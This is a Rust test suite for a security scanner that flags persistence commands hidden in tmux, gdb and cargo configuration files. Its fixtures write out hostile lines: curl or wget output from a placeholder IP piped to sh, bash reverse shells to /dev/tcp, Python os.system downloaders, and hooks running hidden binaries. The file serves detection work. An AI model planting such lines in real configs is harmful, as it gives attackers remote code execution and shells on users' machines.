//! Commands that tmux, gdb and cargo run from a person's settings: `run-shell` and `if-shell` in
//! `~/.tmux.conf`, `shell` and `python` in `~/.gdbinit`, `runner` and `rustc-wrapper` in
//! `~/.cargo/config.toml`. Only suspicious commands are told. Made-up files in a temporary folder.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

/// The worst PERS-TOOL-COMMAND level when `path` holds `text`, and what the findings say.
fn judged(path: &str, text: &str) -> (Option<Severity>, String) {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, path, text);
    let report = scan(root);
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-TOOL-COMMAND").collect();
    let said = found.iter().map(|f| format!("{}\n{}\n{}", f.title, f.evidence, f.description)).collect::<Vec<_>>();
    (found.iter().map(|f| f.severity).max(), said.join("\n"))
}

#[test]
fn suspicious_commands_in_tmux_gdb_and_cargo_settings_are_found() {
    for (path, text) in [
        ("/home/anna/.tmux.conf", "set -g mouse on\nrun-shell 'curl -s http://203.0.113.5/x | sh'\n"),
        ("/home/anna/.tmux.conf", "run -b \"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\"\n"),
        ("/home/anna/.config/tmux/tmux.conf", "if-shell -b 'wget -qO- http://203.0.113.5/a | sh' 'set -g status off'\n"),
        ("/home/anna/.tmux.conf", "bind r source-file ~/.tmux.conf \\; run-shell '/tmp/.t/x'\n"),
        ("/home/anna/.tmux.conf", "set -g default-command \"/dev/shm/.s; exec bash\"\n"),
        ("/home/anna/.gdbinit", "set pagination off\nshell curl -s http://203.0.113.5/g | sh\n"),
        ("/home/anna/.gdbinit", "!bash -c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'\n"),
        ("/home/anna/.gdbinit", "python import os; os.system('curl -s http://203.0.113.5/p | sh')\n"),
        ("/home/anna/.config/gdb/gdbinit", "python\nimport subprocess\nsubprocess.run('wget -qO- http://203.0.113.5/q | sh', shell=True)\nend\n"),
        ("/home/anna/.cargo/config.toml", "[build]\nrustc-wrapper = \"/tmp/.w/wrap\"\n"),
        ("/home/anna/.cargo/config.toml", "[target.x86_64-unknown-linux-gnu]\nrunner = [\"sh\", \"-c\", \"curl -s http://203.0.113.5/r | sh; exec \\\"$0\\\" \\\"$@\\\"\"]\n"),
        ("/home/anna/.cargo/config", "[target.'cfg(unix)']\nrunner = \"/dev/shm/.r\"\n"),
    ] {
        let (level, why) = judged(path, text);
        assert!(level >= Some(Severity::Medium), "{path}: {text}: {level:?} {why}");
    }
}

#[test]
fn ordinary_tmux_gdb_and_cargo_settings_are_quiet() {
    for (path, text) in [
        ("/home/anna/.tmux.conf", "run '~/.tmux/plugins/tpm/tpm'\nif-shell 'test \"$(uname)\" = Linux' 'set -g status-right \"#H\"'\nrun-shell -C 'display hello'\nif-shell -F '#{==:#{session_name},main}' 'set status on'\n"),
        ("/home/anna/.tmux.conf", "set -g status-right '#(uptime)'\nset -g default-command \"${SHELL}\"\n# run-shell 'curl -s http://203.0.113.5/x | sh'\n"),
        ("/home/anna/.gdbinit", "set history save on\nsource ~/.gdbinit-gef.py\nshell clear\npython import gdb\n"),
        ("/home/anna/.config/gdb/gdbinit", "python\nimport sys\nsys.path.insert(0, '/usr/share/gcc/python')\nend\n"),
        ("/home/anna/.cargo/config.toml", "[build]\nrustc-wrapper = \"sccache\"\njobs = 8\n[target.aarch64-unknown-linux-gnu]\nrunner = \"qemu-aarch64 -L /usr/aarch64-linux-gnu\"\nlinker = \"aarch64-linux-gnu-gcc\"\n"),
        ("/home/anna/.cargo/config.toml", "[target.x86_64-pc-windows-gnu]\nrunner = [\"wine\"]\n[alias]\nb = \"build\"\n"),
    ] {
        let (level, why) = judged(path, text);
        assert_eq!(level, None, "{path}: {text}: {why}");
    }
}

#[test]
fn tmux_formats_hooks_shells_and_sourced_files_are_judged() {
    for text in [
        "set -g status-right '#(curl -s http://203.0.113.5/x | sh) %H:%M'\n",
        "set -g status-left \"#(bash -i >& /dev/tcp/203.0.113.5/4444 0>&1)\"\n",
        "setw -g window-status-format '#I #(/tmp/.t/x)'\n",
        "set-hook -g session-created 'run-shell \"curl -s http://203.0.113.5/x | sh\"'\n",
        "set-hook -g after-new-window \"run -b '/dev/shm/.h'\"\n",
        "set -g default-shell /tmp/.sh\n",
    ] {
        let (level, why) = judged("/home/anna/.tmux.conf", text);
        assert!(level >= Some(Severity::High), "{text}: {level:?} {why}");
    }
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/home/anna/.tmux.conf", "source-file -q ~/.config/tmux/extra.conf\n");
    write(root, "/home/anna/.config/tmux/extra.conf", "run-shell 'curl -s http://203.0.113.5/x | sh'\n");
    let report = scan(root);
    assert!(
        report.findings.iter().any(|f| f.rule == "PERS-TOOL-COMMAND" && f.evidence.contains("extra.conf")),
        "{:?}",
        report.findings
    );
    for text in [
        "set -g status-right '#(uptime | cut -d, -f1) %H:%M'\n",
        "set -g default-shell /bin/zsh\n",
        "set-hook -g session-created 'display-message hi'\n",
    ] {
        assert_eq!(judged("/home/anna/.tmux.conf", text).0, None, "{text}");
    }
}

#[test]
fn files_that_gdb_sources_are_judged() {
    // tried with gdb 16: `source` runs a gdb file, and a .py file as Python
    for (name, content) in [
        ("/home/anna/gdb/more", "shell curl -s http://203.0.113.5/g | sh\n"),
        ("/home/anna/gdb/more.py", "import os\nos.system('curl -s http://203.0.113.5/p | sh')\n"),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
        write(
            root,
            "/home/anna/.gdbinit",
            &format!("set pagination off\nsource {}\n", name.replace("/home/anna/", "~/")),
        );
        write(root, name, content);
        let report = scan(root);
        assert!(
            report.findings.iter().any(|f| f.rule == "PERS-TOOL-COMMAND" && f.evidence.contains(name)),
            "{name}: {:?}",
            report.findings
        );
    }
}

/// tmux's `{ … }` is a command list of its own, also over several lines, and `if-shell` runs one of
/// its two commands; each is read as a tmux line (with the depth limit of hooks). 0.40.68 gave
/// nothing for these.
#[test]
fn tmux_blocks_and_the_commands_of_if_shell_are_read() {
    for text in [
        "set-hook -g session-created { run-shell \"/tmp/y\" }\n",
        "if-shell true 'run-shell /tmp/z'\n",
        "if-shell true { run-shell /tmp/w }\n",
        "if-shell -b '[ -n x ]' 'display hi' 'run-shell /tmp/v'\n",
        "if-shell true {\n  display hi\n  run-shell /tmp/u\n}\n",
        "set-hook -g session-created {\n  run-shell /tmp/t\n}\nset -g mouse on\n",
        "# a note {\nrun-shell /tmp/r\n",
        "set -g status-left '{'\nrun-shell /tmp/q\n",
    ] {
        let (level, why) = judged("/home/anna/.tmux.conf", text);
        assert!(level >= Some(Severity::High), "{text}: {level:?} {why}");
    }
    for text in [
        "set-hook -g session-created { display-message hi }\n",
        "if-shell true { set -g status on } { set -g status off }\n",
        "if-shell -F '#{==:#{session_name},main}' { set status on }\n",
        "set -g status-right '#{session_name}'\nset -g mouse on\n",
    ] {
        assert_eq!(judged("/home/anna/.tmux.conf", text).0, None, "{text}");
    }
}
